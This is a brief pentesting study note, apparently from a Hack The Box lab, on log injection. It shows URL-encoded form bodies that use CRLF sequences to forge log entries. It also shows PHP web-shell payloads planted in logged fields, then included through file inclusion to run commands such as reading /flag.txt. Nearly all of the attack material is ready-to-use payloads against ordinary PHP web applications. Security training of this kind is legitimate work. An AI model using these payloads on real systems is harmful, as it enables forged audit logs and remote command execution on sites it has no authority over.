# Log Injection

Input logged unescaped lets an injected `%0d%0a` start a new log line - forging entries or planting code. Typical setup: a contact form whose blocked attempts are logged, plus a viewer at `/log.php` (admin-only; fuzz for exposed `*.log` too).

CRLF test - `test1'` and `test2` land on separate lines:

```
name=testuser&email=testuser@test.htb&phone=123&message=test1'%0d%0atest2
```

Forge a trustworthy-looking entry:

```
message=test1';%0a%0dMalicious+message+from+admin+(127.0.0.1):+'+OR1=1+--+-
```

## Log poisoning -> RCE

Plant PHP in a logged field, then include the log via **LFI** (File Inclusion module):

```
message=<?php+system($_GET['c']);+?>
```

Filter-bypass (HTB lab): if `message` is sanitised/logged but `name` is not, hide the payload in `name` while keeping `message` benign so it still logs:

```
name=<?php+system("cat+/flag.txt");+?>&email=ryansam%40gmail.com&phone=123&message=<?php+system("cat+/flag.txt");+?>
```

View `/log.php` source (one entry per line); output appears as the `name` value. Body is url-encoded, so spaces are `+` and `@` is `%40`.
